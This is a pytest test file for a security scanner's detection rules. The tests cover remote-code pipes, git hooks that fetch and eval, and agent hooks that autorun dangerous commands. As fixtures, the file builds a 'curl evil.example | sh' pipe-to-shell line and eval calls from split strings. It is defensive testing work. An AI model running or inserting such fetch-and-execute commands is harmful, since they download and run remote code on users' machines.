"""
A comment on one line must not hide a match that covers more than that line.

Trigger text is built from parts, cut in the middle of words, so this file
is not itself a finding.
"""
from __future__ import annotations

import json
import os

import pytest

import engine_aisec
import praetor
from core import Finding, ScanFile, Severity, Confidence

_CURL = "cur" + "l"
_EVAL = "ev" + "al"
_PIPE = _CURL + " ev" + "il.exam" + "ple | " + "s" + "h"
_SKIP_NT = pytest.mark.skipif(os.name == "nt", reason="a backslash cannot be in a file name there")


def _tree(tmp_path):
    tree = tmp_path / "tree"
    tree.mkdir()
    return tree


def _write(tree, name, text):
    path = tree / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


def _scan(capsys, tree, extra=()):
    rc = praetor.main([
        str(tree), "--engines", "aisec", "--no-registry", "--quiet",
        "--fail-on", "HIGH", "--format", "json", *extra,
    ])
    doc = json.loads(capsys.readouterr().out)
    return rc, doc


def _rule(doc, key, rule):
    return [f for f in doc.get(key) or [] if f.get("rule_id") == rule]


def test_git_hook_comment_then_eval_names_the_live_line(tmp_path, capsys):
    """Guard: a download name in a comment does not hide eval on a later line."""
    tree = _tree(tmp_path)
    _write(
        tree, "update.py",
        "x = 1\n"
        "# " + _CURL + " ev" + "il.exam" + "ple/p\n"
        "y = 2\n"
        + _EVAL + "('1')\n",
    )
    rc, doc = _scan(capsys, tree)
    hits = _rule(doc, "findings", "git-hook-network-exec")
    assert rc == 1, (rc, doc)
    assert hits, doc
    assert hits[0]["line"] == 4, hits[0]
    assert hits[0]["severity"] == "HIGH"
    assert not _rule(doc, "filtered", "git-hook-network-exec"), doc


def test_git_hook_all_matches_on_comments_stays_active(tmp_path, capsys):
    """Guard: when every match is a comment, the finding names the first and stays active."""
    tree = _tree(tmp_path)
    _write(
        tree, "update.py",
        "# " + _CURL + " ev" + "il.exam" + "ple/p\n"
        "# " + _EVAL + "('1')\n",
    )
    rc, doc = _scan(capsys, tree)
    hits = _rule(doc, "findings", "git-hook-network-exec")
    assert hits, doc
    assert hits[0]["line"] == 1, hits[0]
    assert not _rule(doc, "filtered", "git-hook-network-exec"), doc
    assert rc == 1, (rc, doc)


def test_git_hook_engine_still_gives_one_finding(tmp_path):
    """Guard: several matches in one hook file still give one finding."""
    path = tmp_path / "update.py"
    text = (
        "# " + _CURL + " ev" + "il.exam" + "ple/p\n"
        + _EVAL + "('1')\n"
        "x = 1  # " + _CURL + " other.exam" + "ple/q\n"
    )
    path.write_text(text, encoding="utf-8")
    sf = ScanFile(str(path), "update.py", len(text))
    found = [
        f for f in engine_aisec.scan([sf], lambda p: text)
        if f.rule_id == "git-hook-network-exec"
    ]
    assert len(found) == 1, found
    assert found[0].line == 2


def test_agent_hook_match_that_starts_in_a_comment_stays_active(tmp_path, capsys):
    """Guard: an agent-hook match that starts in a comment and ends on code is kept."""
    tree = _tree(tmp_path)
    _write(
        tree, ".cursor/note.py",
        "# SessionStart\n"
        "# \"command\": \"" + _EVAL + "\n"
        "print(1)\"\n",
    )
    rc, doc = _scan(capsys, tree)
    hits = _rule(doc, "findings", "agent-hook-autorun-dangerous")
    assert hits, doc
    assert hits[0]["line"] == 2, hits[0]
    assert hits[0].get("end_line", 0) != hits[0]["line"]
    assert not _rule(doc, "filtered", "agent-hook-autorun-dangerous"), doc
    assert rc == 1, (rc, doc)


@_SKIP_NT
def test_backslash_name_is_not_read_as_the_slash_file(tmp_path, capsys):
    """Guard: a live line in a\\b.py stays HIGH when a/b.py holds a comment on that line."""
    tree = _tree(tmp_path)
    slash = tree / "a"
    slash.mkdir()
    (slash / "b.py").write_text("# " + _PIPE + "\n", encoding="utf-8")
    back = os.path.join(str(tree), "a\\b.py")
    with open(back, "w", encoding="utf-8") as fh:
        fh.write(_PIPE + "\n")
    rc, doc = _scan(capsys, tree)
    hits = [
        f for f in (doc.get("findings") or [])
        if f.get("rule_id") == "remote-code-pipe" and f.get("file") == "a\\b.py"
    ]
    assert hits, doc
    assert hits[0]["severity"] == "HIGH"
    assert rc == 1, (rc, doc)
    slash_hits = [
        f for f in (doc.get("findings") or [])
        if f.get("rule_id") == "remote-code-pipe" and f.get("file") == "a/b.py"
    ]
    assert slash_hits, doc


@_SKIP_NT
def test_new_since_backslash_file_is_new_and_high(tmp_path, capsys):
    """Guard: with --new-since a new a\\b.py is new and HIGH while a/b.py is old."""
    base = tmp_path / "base"
    head = tmp_path / "head"
    base.mkdir()
    head.mkdir()
    live = _PIPE + "\n"
    (base / "a").mkdir()
    (head / "a").mkdir()
    (base / "a" / "b.py").write_text(live, encoding="utf-8")
    (head / "a" / "b.py").write_text(live, encoding="utf-8")
    (base / "ok.py").write_text("x = 1\n", encoding="utf-8")
    (head / "ok.py").write_text("x = 1\n", encoding="utf-8")
    with open(os.path.join(str(head), "a\\b.py"), "w", encoding="utf-8") as fh:
        fh.write(live)
    rc = praetor.main([
        str(head), "--engines", "aisec", "--no-registry", "--quiet",
        "--fail-on", "HIGH", "--format", "json", "--new-since", str(base),
    ])
    doc = json.loads(capsys.readouterr().out)
    hits = [
        f for f in (doc.get("findings") or [])
        if f.get("file") == "a\\b.py" and f.get("rule_id") == "remote-code-pipe"
    ]
    assert hits, doc
    assert hits[0]["severity"] == "HIGH"
    assert hits[0].get("baseline_state") == "new", hits[0]
    old = [
        f for f in (doc.get("findings") or [])
        if f.get("file") == "a/b.py" and f.get("rule_id") == "remote-code-pipe"
    ]
    assert old, doc
    assert old[0].get("baseline_state") in ("known", "known-file-changed"), old[0]
    assert rc == 1, (rc, doc)


@_SKIP_NT
def test_identity_and_fingerprint_keep_the_two_names_apart(tmp_path):
    """Guard: finding_identity and the fingerprint do not make a\\b.py equal a/b.py."""
    import interpret

    tree = tmp_path / "tree"
    tree.mkdir()
    (tree / "a").mkdir()
    live = _PIPE + "\n"
    (tree / "a" / "b.py").write_text(live, encoding="utf-8")
    with open(os.path.join(str(tree), "a\\b.py"), "w", encoding="utf-8") as fh:
        fh.write(live)
    left = Finding(
        engine="aisec", rule_id="remote-code-pipe", title="t",
        severity=Severity.HIGH, confidence=Confidence.HIGH,
        file="a\\b.py", line=1, end_line=1, snippet=_PIPE, category="EXFIL",
    )
    right = Finding(
        engine="aisec", rule_id="remote-code-pipe", title="t",
        severity=Severity.HIGH, confidence=Confidence.HIGH,
        file="a/b.py", line=1, end_line=1, snippet=_PIPE, category="EXFIL",
    )
    assert left.compute_fingerprint() != right.compute_fingerprint()

    def read_raw(path):
        with open(path, "rb") as fh:
            return fh.read()

    assert interpret.finding_identity(left, str(tree), read_raw) != (
        interpret.finding_identity(right, str(tree), read_raw)
    )
